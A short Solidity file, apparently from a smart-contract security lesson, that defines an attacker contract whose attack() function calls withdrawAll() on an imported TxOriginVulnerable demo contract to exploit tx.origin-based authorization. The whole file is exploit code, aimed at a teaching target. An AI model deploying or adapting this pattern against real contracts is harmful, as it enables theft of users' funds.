// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

import "./TxOriginVulnerable.sol";

contract TxOriginAttacker {

    TxOriginVulnerable public immutable target;

    constructor(address _target) {
        target = TxOriginVulnerable(_target);
    }

    // L'attaquant appelle cette fonction
    function attack() external {
        target.withdrawAll();
    }
}

